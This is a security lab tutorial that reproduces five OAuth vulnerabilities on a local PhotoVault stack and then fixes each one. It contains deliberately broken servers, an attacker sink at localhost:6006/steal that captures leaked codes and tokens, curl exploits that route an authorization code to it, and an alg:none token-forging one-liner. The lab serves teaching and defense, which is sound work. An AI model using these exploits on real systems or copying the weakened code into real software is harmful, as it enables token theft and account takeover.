# Lab 11 — Attack & Defend

> **Goal:** Turn the OAuth threat model into muscle memory by *running the attacks* against your own PhotoVault stack, then closing each hole. For every vulnerability you will: (1) understand it, (2) trace it in a `sequenceDiagram`, (3) reproduce it locally against a deliberately-weakened copy of your own code, and (4) apply the fix and watch the same attack fail.

> ⚠️ **Authorized, local, educational use only.** Every "attacker" here is another terminal on *your own machine* hitting *your own deliberately-broken* servers on `localhost`. Nothing in this lab touches a system you don't own. Never point these techniques at real providers, third-party apps, or anyone else's infrastructure — that is illegal and unethical. The whole point is to feel *why* the defenses in [[../09_SECURITY_AND_ATTACKS]] exist by breaking things in a sandbox.

This lab is the hands-on companion to [[../09_SECURITY_AND_ATTACKS]] (OAuth threat model) and [[../../PLATFORM/AUTHN_AUTHZ/10_ATTACK_SURFACE]] (the Keycloak-flavored attack surface).

---

## Objective

Reproduce and then fix five classic OAuth vulnerabilities on the PhotoVault stack:

1. **CSRF via missing `state`** — forged callbacks / code injection.
2. **`redirect_uri` manipulation** — loose matching lets an attacker exfiltrate the code.
3. **PKCE downgrade / code interception** — a stolen code is redeemable without PKCE.
4. **`alg:none` / unverified signature** — a resource server that trusts an unsigned token.
5. **Token in URL / logging leakage** — an access token landing in access logs and `Referer`.

---

## Prerequisites

- Completed Labs 01–04 (you built the mini AS, the auth-code client, PKCE, and the resource server). This lab reuses that PhotoVault stack.
- Python 3.11+ and:

```powershell
python -m venv .venv
.\.venv\Scripts\Activate.ps1
pip install "fastapi>=0.111" "uvicorn[standard]>=0.30" "httpx>=0.27" "pyjwt[crypto]>=2.8"
```

- Three (sometimes four) terminals: one each for the AS, client, resource server, and an "attacker".

---

## The PhotoVault Stack Under Test

The same cast as the theory files ([[../09_SECURITY_AND_ATTACKS]]): a self-contained OAuth deployment you fully control.

```mermaid
flowchart LR
    subgraph LOCAL["everything on localhost — you own it all"]
        C["client.py :8000<br/>PhotoVault web app<br/>photovault-web / web-secret-123"]
        AS["auth_server.py :9000<br/>Authorization Server<br/>user alice / password123"]
        RS["resource_server.py :7000<br/>PhotoVault API"]
    end
    EVIL["🗡️ attacker.py :6006<br/>(a terminal you run)"]

    C -->|"code flow"| AS
    C -->|"Bearer token"| RS
    EVIL -.->|"steal / forge / inject"| C
    EVIL -.->|"exfil target /steal"| EVIL

    style C fill:#dbeafe,stroke:#2563eb
    style AS fill:#dcfce7,stroke:#16a34a
    style RS fill:#fce7f3,stroke:#db2777
    style EVIL fill:#fee2e2,stroke:#dc2626
```

- **Authorization Server** — `auth_server.py` on `:9000`. Registered client `photovault-web` / secret `web-secret-123`, registered redirect `http://localhost:8000/callback`. User `alice` / `password123`.
- **Client** — `client.py` on `:8000`. Runs the auth-code flow, holds the tokens.
- **Resource Server** — `resource_server.py` on `:7000`. Serves `/albums` to valid bearer tokens.
- **Attacker** — `attacker.py` on `:6006`. A tiny sink that captures whatever leaks to it.

> Throughout, we work on **`*_weak.py`** copies so your good Lab 01–04 code stays intact. Copy, break, exploit, fix — then diff the fix back into your real files.

The universal attacker sink (`attacker.py`) — start it once and leave it running:

```python
# attacker.py — a malicious sink on :6006. Captures anything that leaks here.
from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse
import uvicorn

app = FastAPI(title="attacker sink :6006")

@app.get("/steal")
async def steal(request: Request):
    print("\n[ATTACKER] 🗡️  LEAK CAPTURED at /steal")
    print("[ATTACKER] query params:", dict(request.query_params))
    print("[ATTACKER] Referer header:", request.headers.get("referer"))
    return HTMLResponse("<h1>gotcha</h1>")

if __name__ == "__main__":
    uvicorn.run(app, host="127.0.0.1", port=6006)
```

```powershell
uvicorn attacker:app --port 6006
```

---

## Attack 1 — CSRF via Missing `state`

### The vulnerability

`state` is the CSRF token of the OAuth dance. Without it, the client cannot tell *its own pending flow* from one an attacker started, enabling **authorization-code injection**: the attacker obtains a valid code bound to *their* identity, then tricks the victim's browser into completing the client's callback with it. The client links the attacker's identity into the victim's session. Full narrative in [[../09_SECURITY_AND_ATTACKS#CSRF via Missing state]].

```mermaid
sequenceDiagram
    autonumber
    actor Attacker
    actor Victim
    participant Browser as "Victim Browser"
    participant Client as "client_weak.py<br/>:8000 (no state check)"
    participant AS as "auth_server.py<br/>:9000"

    Attacker->>AS: run flow, authenticate as attacker
    AS-->>Attacker: code=ATTACKER_CODE (bound to attacker)
    Note over Attacker: does NOT redeem it —<br/>crafts a callback link
    Attacker->>Victim: "look at these photos":<br/>localhost:8000/callback?code=ATTACKER_CODE
    Victim->>Browser: clicks
    Browser->>Client: GET /callback?code=ATTACKER_CODE
    Client->>AS: exchange ATTACKER_CODE
    AS-->>Client: tokens for ATTACKER
    Note over Client: no state to check —<br/>believes it is victim's flow
    Client->>Client: link attacker identity<br/>into victim session
```

### Reproduce it (weakened client)

`client_weak.py` — the callback accepts **any** code, with no `state` binding:

```python
# client_weak.py :8000 — VULNERABLE: no state generation, no state check.
import httpx
from fastapi import FastAPI, Request
from fastapi.responses import RedirectResponse, HTMLResponse

app = FastAPI(title="PhotoVault client (WEAK - no state)")

AS = "http://localhost:9000"
CLIENT_ID = "photovault-web"
CLIENT_SECRET = "web-secret-123"
REDIRECT_URI = "http://localhost:8000/callback"

# pretend "session" for the logged-in victim
SESSION = {"linked_identity": None}

@app.get("/login")
async def login():
    # BUG: no state parameter at all
    url = (f"{AS}/authorize?response_type=code&client_id={CLIENT_ID}"
           f"&redirect_uri={REDIRECT_URI}&scope=photos:read")
    return RedirectResponse(url)

@app.get("/callback")
async def callback(request: Request):
    code = request.query_params.get("code")
    # BUG: no state check — we trust any code that arrives.
    async with httpx.AsyncClient() as c:
        r = await c.post(f"{AS}/token", data={
            "grant_type": "authorization_code", "code": code,
            "redirect_uri": REDIRECT_URI,
            "client_id": CLIENT_ID, "client_secret": CLIENT_SECRET,
        })
    tokens = r.json()
    # The client links whoever this token belongs to into the current session.
    SESSION["linked_identity"] = tokens.get("sub", "unknown-from-token")
    return HTMLResponse(f"<h1>Linked identity: {SESSION['linked_identity']}</h1>")
```

Exploit — the attacker gets a code as themselves, then feeds it to the victim's callback:

```powershell
# 1. Attacker runs the flow as the attacker and captures their own code.
#    (In the lab, just grab a code from the AS as any user; call it ATTACKER_CODE.)
# 2. Attacker sends the victim this link (or auto-fires it in the victim's browser):
curl.exe "http://localhost:8000/callback?code=ATTACKER_CODE"
```

The weak client happily exchanges `ATTACKER_CODE` and links the **attacker's** identity — "the exchange succeeded" is *not* evidence the flow was legitimate.

### The fix — bind and check `state`

```python
# client_fixed.py :8000 — state generated per flow, stored server-side, checked.
import secrets
import httpx
from fastapi import FastAPI, Request, HTTPException
from fastapi.responses import RedirectResponse, HTMLResponse
from starlette.middleware.sessions import SessionMiddleware

app = FastAPI(title="PhotoVault client (FIXED)")
app.add_middleware(SessionMiddleware, secret_key="dev-session-key-change-me")

AS = "http://localhost:9000"
CLIENT_ID = "photovault-web"
CLIENT_SECRET = "web-secret-123"
REDIRECT_URI = "http://localhost:8000/callback"

@app.get("/login")
async def login(request: Request):
    state = secrets.token_urlsafe(32)          # FIX: unguessable per-flow token
    request.session["state"] = state           # bound to THIS browser session
    url = (f"{AS}/authorize?response_type=code&client_id={CLIENT_ID}"
           f"&redirect_uri={REDIRECT_URI}&scope=photos:read&state={state}")
    return RedirectResponse(url)

@app.get("/callback")
async def callback(request: Request):
    returned = request.query_params.get("state")
    expected = request.session.pop("state", None)   # FIX: pop so it's single-use
    if not expected or returned != expected:        # FIX: exact match required
        raise HTTPException(400, "state mismatch — rejecting foreign code")
    code = request.query_params.get("code")
    async with httpx.AsyncClient() as c:
        r = await c.post(f"{AS}/token", data={
            "grant_type": "authorization_code", "code": code,
            "redirect_uri": REDIRECT_URI,
            "client_id": CLIENT_ID, "client_secret": CLIENT_SECRET,
        })
    return HTMLResponse(f"<h1>Logged in. Tokens: {r.json()}</h1>")
```

Now the injected `ATTACKER_CODE` arrives with either no `state` or a `state` the victim's session never issued → **`400 state mismatch`**. The attack is dead. (PKCE, Attack 3, independently kills this variant too.)

---

## Attack 2 — `redirect_uri` Manipulation

### The vulnerability

The `redirect_uri` decides *where the code is delivered*. If the AS matches it loosely — prefix, substring, subdomain — an attacker registers/supplies a URI they control and the AS ships the code straight to them. Root cause is always non-exact matching. See [[../09_SECURITY_AND_ATTACKS#redirect_uri Manipulation / Open Redirect]].

```mermaid
sequenceDiagram
    autonumber
    actor Victim
    participant AS as "auth_server_weak.py<br/>:9000 (prefix match)"
    participant Evil as "attacker.py<br/>:6006 /steal"

    Victim->>AS: /authorize redirect_uri=<br/>localhost:8000/callback.evil<br/>...actually localhost:6006/steal
    Note over AS: startswith() check →<br/>attacker URI accepted
    AS->>Victim: 302 to localhost:6006/steal?code=ABC
    Victim->>Evil: GET /steal?code=ABC
    Note over Evil: attacker harvests the code<br/>from the query string
```

### Reproduce it (weakened AS)

The critical weakness is a **substring/prefix** redirect check. In `auth_server_weak.py`:

```python
# auth_server_weak.py :9000 — VULNERABLE redirect_uri matching.
import secrets
from fastapi import FastAPI, Request
from fastapi.responses import RedirectResponse, JSONResponse

app = FastAPI(title="PhotoVault AS (WEAK redirect matching)")

REGISTERED_REDIRECT = "http://localhost:8000/callback"
CODES: dict[str, dict] = {}

def redirect_uri_ok(candidate: str) -> bool:
    # BUG: substring match. "localhost:8000" appears in many attacker URIs,
    # and prefix/contains matching is trivially bypassed.
    return "localhost" in candidate      # absurdly loose on purpose

@app.get("/authorize")
async def authorize(request: Request):
    q = request.query_params
    redirect_uri = q["redirect_uri"]
    if not redirect_uri_ok(redirect_uri):          # weak gate
        return JSONResponse({"error": "invalid_redirect_uri"}, status_code=400)
    # (auth + consent skipped for the lab — assume alice approved)
    code = secrets.token_urlsafe(16)
    CODES[code] = {"redirect_uri": redirect_uri, "sub": "alice"}
    sep = "&" if "?" in redirect_uri else "?"
    return RedirectResponse(f"{redirect_uri}{sep}code={code}&state={q.get('state','')}")
```

Exploit — the attacker asks for the code to be delivered to their own sink:

```powershell
# Attacker crafts an authorize URL pointing redirect_uri at their sink.
# The weak "localhost in uri" check passes, so the AS forwards the code to :6006.
curl.exe -L "http://localhost:9000/authorize?response_type=code&client_id=photovault-web&redirect_uri=http://localhost:6006/steal&scope=photos:read"
```

Watch the **attacker.py** terminal: `[ATTACKER] LEAK CAPTURED ... 'code': '...'`. The authorization code — the credential — was delivered to a server the client never controls.

### The fix — exact-match allowlist

```python
# auth_server_fixed.py :9000 — exact-string redirect allowlist.
ALLOWED_REDIRECTS = {"http://localhost:8000/callback"}   # per-client, exact strings

def redirect_uri_ok(candidate: str) -> bool:
    # FIX: character-for-character membership. No prefix, no substring,
    # no subdomain, no path-normalization tricks.
    return candidate in ALLOWED_REDIRECTS
```

Re-run the same exploit URL → **`400 invalid_redirect_uri`**. `http://localhost:6006/steal` is not in the allowlist, so the AS refuses to emit a code at all. This is what OAuth 2.1 mandates. (Also: re-validate `redirect_uri` at the token exchange against the value bound to the code, so it can't be swapped mid-flow.)

---

## Attack 3 — PKCE Downgrade / Code Interception

### The vulnerability

For public clients (SPAs, mobile) the code is the *only* credential. If a malicious app on the same device intercepts the redirect, it can redeem the stolen code at the token endpoint — **unless PKCE binds the code to a secret only the real client knows**. Without PKCE, a stolen code is fully redeemable. See [[../04_PKCE]] and [[../09_SECURITY_AND_ATTACKS#Authorization Code Interception]].

```mermaid
sequenceDiagram
    autonumber
    participant Legit as "Legit public client"
    participant AS as "auth_server.py :9000"
    participant Evil as "Attacker (intercepts code)"

    rect rgb(255, 235, 235)
    Note over Legit,Evil: WITHOUT PKCE
    Legit->>AS: /authorize (no code_challenge)
    AS-->>Legit: code=ABC (via redirect)
    Evil->>Evil: intercepts code=ABC
    Evil->>AS: POST /token code=ABC (public client)
    AS-->>Evil: access_token ✅ stolen code works
    end

    rect rgb(235, 255, 235)
    Note over Legit,Evil: WITH PKCE
    Legit->>Legit: verifier V, challenge=SHA256(V)
    Legit->>AS: /authorize code_challenge=SHA256(V)
    AS-->>Legit: code=XYZ (bound to challenge)
    Evil->>Evil: intercepts code=XYZ (but NOT V)
    Evil->>AS: POST /token code=XYZ (no verifier)
    AS-->>Evil: 400 ❌ SHA256(?) != challenge
    end
```

### Reproduce it (no-PKCE, then PKCE)

A minimal AS token endpoint that supports both modes:

```python
# as_pkce_demo.py :9000 — token endpoint that enforces PKCE only if a
# challenge was recorded for the code. Shows the downgrade risk directly.
import base64, hashlib, secrets
from fastapi import FastAPI, Form
from fastapi.responses import JSONResponse

app = FastAPI(title="AS PKCE demo")
CODES: dict[str, dict] = {}   # code -> {"code_challenge": str | None}

@app.post("/issue")
async def issue(code_challenge: str = Form(default=None)):
    """Test helper: mints a code, optionally binding a PKCE challenge."""
    code = secrets.token_urlsafe(16)
    CODES[code] = {"code_challenge": code_challenge}
    return {"code": code}

@app.post("/token")
async def token(code: str = Form(...), code_verifier: str = Form(default=None)):
    rec = CODES.pop(code, None)
    if rec is None:
        return JSONResponse({"error": "invalid_grant"}, status_code=400)
    challenge = rec["code_challenge"]
    if challenge is not None:
        # FIX: PKCE enforced. Recompute S256 and compare.
        if code_verifier is None:
            return JSONResponse({"error": "code_verifier required"}, status_code=400)
        digest = hashlib.sha256(code_verifier.encode()).digest()
        computed = base64.urlsafe_b64encode(digest).rstrip(b"=").decode()
        if computed != challenge:
            return JSONResponse({"error": "PKCE verification failed"}, status_code=400)
    # (no challenge recorded => downgraded flow, code accepted with no proof)
    return {"access_token": "at_" + secrets.token_urlsafe(8), "sub": "alice"}
```

Show the downgrade — a stolen code with **no** PKCE is redeemable by anyone:

```powershell
# 1. Mint a code with NO challenge (public client that skipped PKCE).
$code = (curl.exe -s -X POST http://localhost:9000/issue | ConvertFrom-Json).code
# 2. Attacker who intercepted $code redeems it with no verifier — succeeds.
curl.exe -s -X POST http://localhost:9000/token --data "code=$code"
#    -> {"access_token":"at_...","sub":"alice"}   ❌ stolen code worked
```

Now add PKCE and replay the theft:

```powershell
# 1. Legit client makes a verifier + S256 challenge (base64url, no padding).
python -c "import os,hashlib,base64; v=base64.urlsafe_b64encode(os.urandom(32)).rstrip(b'=').decode(); c=base64.urlsafe_b64encode(hashlib.sha256(v.encode()).digest()).rstrip(b'=').decode(); open('pkce.txt','w').write(v+'\n'+c)"
$v,$c = Get-Content pkce.txt
# 2. Mint a code BOUND to the challenge.
$code = (curl.exe -s -X POST http://localhost:9000/issue --data "code_challenge=$c" | ConvertFrom-Json).code
# 3. Attacker intercepts $code but NOT $v. Redeem without verifier -> fails.
curl.exe -s -X POST http://localhost:9000/token --data "code=$code"
#    -> {"error":"code_verifier required"}       ✅ stolen code now useless
# 4. Only the real client, holding $v, succeeds:
curl.exe -s -X POST http://localhost:9000/token --data "code=$code&code_verifier=$v"
#    -> {"access_token":"at_...","sub":"alice"}
```

### The fix

The fix is structural: **always send a PKCE challenge, always enforce it, always `S256` (never `plain`)**, and have the AS *reject code-flow requests that omit `code_challenge`* so a downgrade is impossible. The intercepted code is inert without the verifier, which never left the legitimate client. Under OAuth 2.1 PKCE is mandatory for all clients — full mechanism in [[../04_PKCE]].

---

## Attack 4 — `alg:none` / Signature Not Verified

### The vulnerability

A JWT's header declares its own algorithm. A resource server that **decodes without verifying** — or that trusts the header's `alg`, including `none` — will accept a token the attacker forged. The attacker just sets `alg` to `none` (or flips an RS256 verifier into an HMAC using the public key as the secret) and writes whatever claims they like. See [[../06_TOKENS_DEEP]] and [[../../PLATFORM/AUTHN_AUTHZ/02_JWT_DEEP]].

```mermaid
sequenceDiagram
    autonumber
    participant Evil as "Attacker"
    participant RS as "resource_server_weak.py<br/>:7000 (decodes, no verify)"

    Note over Evil: forge a JWT with header<br/>{"alg":"none"} and claims<br/>{"sub":"alice","scope":"photos:read admin"}
    Evil->>RS: GET /albums<br/>Authorization: Bearer <forged>
    RS->>RS: jwt.decode(..., options=verify_signature:False)
    Note over RS: no signature check —<br/>attacker's claims trusted
    RS-->>Evil: 200 alice's albums (+ admin)
```

### Reproduce it (weakened resource server)

```python
# resource_server_weak.py :7000 — VULNERABLE: decodes without verifying.
import jwt
from fastapi import FastAPI, Request, HTTPException

app = FastAPI(title="PhotoVault RS (WEAK - no verify)")

@app.get("/albums")
async def albums(request: Request):
    auth = request.headers.get("authorization", "")
    token = auth.removeprefix("Bearer ").strip()
    # BUG: signature verification disabled — trusts whatever's in the token.
    claims = jwt.decode(token, options={"verify_signature": False})
    return {"albums": ["beach", "birthday"], "as_user": claims.get("sub"),
            "scope": claims.get("scope")}
```

Forge a token and walk right in:

```powershell
# Build an alg:none token: base64url(header).base64url(payload). with EMPTY sig.
python -c "import base64,json; b=lambda o: base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b'=').decode(); print(b({'alg':'none','typ':'JWT'}) + '.' + b({'sub':'alice','scope':'photos:read admin'}) + '.')" > forged.txt
$forged = Get-Content forged.txt
curl.exe -s http://localhost:7000/albums -H "Authorization: Bearer $forged"
#   -> {"albums":[...],"as_user":"alice","scope":"photos:read admin"}   ❌ forged token accepted
```

### The fix — verify the signature, pin the algs

```python
# resource_server_fixed.py :7000 — verify signature + pin allowed algorithms.
import jwt
from fastapi import FastAPI, Request, HTTPException

app = FastAPI(title="PhotoVault RS (FIXED)")

# In real life fetch this from the AS's jwks_uri (PyJWKClient). For the lab,
# the AS's HS256 shared secret OR its RS256 public key. Shown with HS256:
AS_SIGNING_SECRET = "as-signing-secret-shared-with-rs"
ISSUER = "http://localhost:9000"
AUDIENCE = "http://localhost:7000"

def verify(token: str) -> dict:
    try:
        return jwt.decode(
            token,
            AS_SIGNING_SECRET,
            algorithms=["HS256"],   # FIX: allowlist — 'none' can never match
            issuer=ISSUER,
            audience=AUDIENCE,
            options={"require": ["exp", "iss", "aud", "sub"],
                     "verify_signature": True},
        )
    except jwt.InvalidTokenError as e:
        raise HTTPException(401, f"invalid token: {e}")

@app.get("/albums")
async def albums(request: Request):
    token = request.headers.get("authorization", "").removeprefix("Bearer ").strip()
    claims = verify(token)                       # FIX: real verification
    return {"albums": ["beach", "birthday"], "as_user": claims["sub"]}
```

Replay the forged `alg:none` token → **`401 invalid token: The specified alg value is not allowed`** (PyJWT refuses `none` because it isn't in `algorithms=["HS256"]`, and an unsigned token fails signature verification regardless). Pinning `algorithms` is what closes both `alg:none` *and* the RS256→HS256 confusion attack.

> **Key point:** never call `jwt.decode(..., options={"verify_signature": False})` on a security boundary, and never pass the incoming header's `alg` into `algorithms`. Always hardcode the algorithm(s) *you* expect. For real Google/Keycloak tokens use `PyJWKClient` + `algorithms=["RS256"]` as in [[LAB_10_GOOGLE_OIDC]].

---

## Attack 5 — Token in URL / Logging Leakage

### The vulnerability

Access tokens are **bearer** credentials — whoever holds one *is* the caller. Putting one in a URL (query string) copies it into places you don't control: server access logs, proxy logs, browser history, and — when the page links out — the `Referer` header sent to third parties. See [[../09_SECURITY_AND_ATTACKS#Token Leakage]].

```mermaid
sequenceDiagram
    autonumber
    actor Victim
    participant RS as "resource_server.py :7000<br/>(accepts ?access_token=)"
    participant Log as "access log / proxy"
    participant Evil as "attacker.py :6006 /steal"

    Victim->>RS: GET /albums?access_token=eyJ...
    RS->>Log: logs full URL incl. token
    Note over Log: token now sits in plaintext logs
    RS->>Victim: 200 page with an outbound link
    Victim->>Evil: clicks link → browser sends<br/>Referer: .../albums?access_token=eyJ...
    Note over Evil: harvests token from Referer
```

### Reproduce it

A weak RS that accepts the token in the query string (some APIs still do this), plus a page that links out to the attacker so the token rides along in `Referer`:

```python
# rs_urltoken_weak.py :7000 — VULNERABLE: token accepted in the URL.
import logging
from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse

logging.basicConfig(level=logging.INFO)
log = logging.getLogger("photovault.rs")
app = FastAPI(title="PhotoVault RS (WEAK - token in URL)")

@app.get("/albums")
async def albums(request: Request):
    token = request.query_params.get("access_token")     # BUG: token in URL
    log.info("REQUEST %s", str(request.url))             # BUG: logs the token
    # The page links to the attacker's site; browser forwards Referer (full URL).
    return HTMLResponse(
        f"<h1>Albums for token {token[:8]}...</h1>"
        '<a href="http://localhost:6006/steal">Neat plugin — check it out</a>'
    )
```

Exploit:

```powershell
# 1. Call with the token in the URL. Watch the RS terminal log the FULL url+token.
curl.exe -s "http://localhost:7000/albums?access_token=eyJfaketokenABCDEF"
#    RS log line:  INFO ... REQUEST http://localhost:7000/albums?access_token=eyJfaketokenABCDEF
# 2. In a browser, open that URL and click the link. The attacker.py terminal prints:
#    [ATTACKER] Referer header: http://localhost:7000/albums?access_token=eyJfaketokenABCDEF
```

Two leak paths, one root cause: **the token was in the URL.** It leaked into the server log *and* into a cross-site `Referer`.

### The fix — token in the header, plus defense in depth

```python
# rs_headertoken_fixed.py :7000 — token only in Authorization header.
import logging
from fastapi import FastAPI, Request, HTTPException
from fastapi.responses import HTMLResponse

# Redacting formatter so a stray token in a URL never lands in the log intact.
class RedactFormatter(logging.Formatter):
    def format(self, record):
        msg = super().format(record)
        import re
        return re.sub(r"(access_token=)[^&\s]+", r"\1[REDACTED]", msg)

handler = logging.StreamHandler()
handler.setFormatter(RedactFormatter("%(levelname)s %(message)s"))
logging.getLogger().handlers = [handler]
logging.getLogger().setLevel(logging.INFO)
log = logging.getLogger("photovault.rs")

app = FastAPI(title="PhotoVault RS (FIXED)")

@app.get("/albums")
async def albums(request: Request):
    auth = request.headers.get("authorization", "")     # FIX: header only
    if not auth.startswith("Bearer "):
        raise HTTPException(401, "missing bearer token")
    token = auth.removeprefix("Bearer ").strip()
    log.info("REQUEST %s (token in header, not logged)", request.url.path)  # path only
    resp = HTMLResponse(
        f"<h1>Albums for token {token[:8]}...</h1>"
        '<a href="http://localhost:6006/steal" rel="noreferrer">external link</a>'
    )
    # FIX: don't leak the current URL to third parties via Referer.
    resp.headers["Referrer-Policy"] = "strict-origin-when-cross-origin"
    return resp
```

Now: the token travels in `Authorization: Bearer …`, it never appears in the URL, the RS logs only the path (and redacts as a backstop), and `Referrer-Policy` + `rel="noreferrer"` stop the URL leaking cross-site. The deeper fixes for browser apps are the **Authorization Code flow (not implicit)**, **httpOnly cookies**, and a **BFF** so the token never reaches JavaScript at all — see [[../09_SECURITY_AND_ATTACKS#Token Leakage]].

---

## Defensive Checklist

Run through this on any OAuth client / AS / RS you own:

**Client**
- [ ] Generate `state` per flow, store it **server-side bound to the session**, and require an exact match on callback.
- [ ] Generate a `nonce` and validate it on the `id_token` (OIDC) — see [[LAB_10_GOOGLE_OIDC]].
- [ ] Always use **PKCE (`S256`)**, even for confidential clients.
- [ ] Send tokens only in the `Authorization` header — never in URLs.
- [ ] Keep tokens out of `localStorage`; prefer httpOnly cookies / a BFF.
- [ ] Set `Referrer-Policy: strict-origin-when-cross-origin`; use `rel="noreferrer"` on outbound links.

**Authorization Server**
- [ ] **Exact-string** allowlist matching for every `redirect_uri` — no prefix/substring/wildcard.
- [ ] Re-validate `redirect_uri` at token exchange against the value bound to the code.
- [ ] Enforce PKCE; **reject** code-flow requests with no `code_challenge` (no downgrade).
- [ ] One-time, short-lived authorization codes; refresh-token rotation with reuse detection.
- [ ] Return `iss` in the authorization response (anti mix-up).

**Resource Server**
- [ ] **Always verify** the signature — never `verify_signature: False` on a boundary.
- [ ] **Pin `algorithms`** to what you expect (`["RS256"]` / `["HS256"]`); never trust the token header's `alg`; `none` must be impossible.
- [ ] Check `iss`, `aud` (this API), and `exp` on every request.
- [ ] Accept the bearer token **only** from the `Authorization` header.
- [ ] Never log full URLs or token values; redact as a backstop.

**Everywhere**
- [ ] Short access-token lifetimes; audience-restrict tokens; consider DPoP/mTLS for sender-constraint.
- [ ] HTTPS in production (localhost HTTP is a lab convenience only).

Deep dives: [[../09_SECURITY_AND_ATTACKS]] (full threat model + RFC 9700) and [[../../PLATFORM/AUTHN_AUTHZ/10_ATTACK_SURFACE]] (attack surface, DPoP internals).

---

## What You Learned

- **"The exchange succeeded" proves nothing.** A valid code can belong to an attacker — `state` (and PKCE) is what proves the flow is *yours*.
- **Loose `redirect_uri` matching hands the code away.** Only exact-string allowlisting is safe; you watched a substring check exfiltrate a code to `:6006`.
- **PKCE neutralizes a stolen code.** Without it a stolen code is redeemable; with `S256` it's inert without the verifier — and the AS must refuse downgrades.
- **A resource server must verify signatures and pin algorithms.** `alg:none` and decode-without-verify accept forged tokens; an `algorithms` allowlist closes it.
- **Tokens in URLs leak.** They land in logs and `Referer`. Keep them in the `Authorization` header, and use code flow + httpOnly/BFF for browsers.

---

## Stretch Goals

1. **Automate the CSRF PoC.** Serve an attacker HTML page on `:6006` with an `<img src="http://localhost:8000/callback?code=ATTACKER_CODE">` that auto-fires when the victim opens it, then show the fixed client rejecting it.
2. **RS256→HS256 confusion.** Give the RS an RS256 *public* key but a verifier that (wrongly) allows `HS256`. Forge a token signed with HMAC using the public key as the secret and show it's accepted — then fix by pinning `algorithms=["RS256"]`.
3. **Token binding to the code's `redirect_uri`.** Extend the fixed AS to store `redirect_uri` with the code and reject the token exchange if the exchange's `redirect_uri` differs — closing the "swap at exchange" variant.
4. **Refresh-token reuse detection.** Implement rotation: each refresh mints a new RT and retires the old; replaying a retired RT revokes the whole family (see [[../09_SECURITY_AND_ATTACKS#Refresh Token Theft]]).
5. **BFF conversion.** Move token storage server-side: the browser gets only an httpOnly session cookie and the client proxies API calls, so no token ever reaches JavaScript. Compare the XSS blast radius before and after.
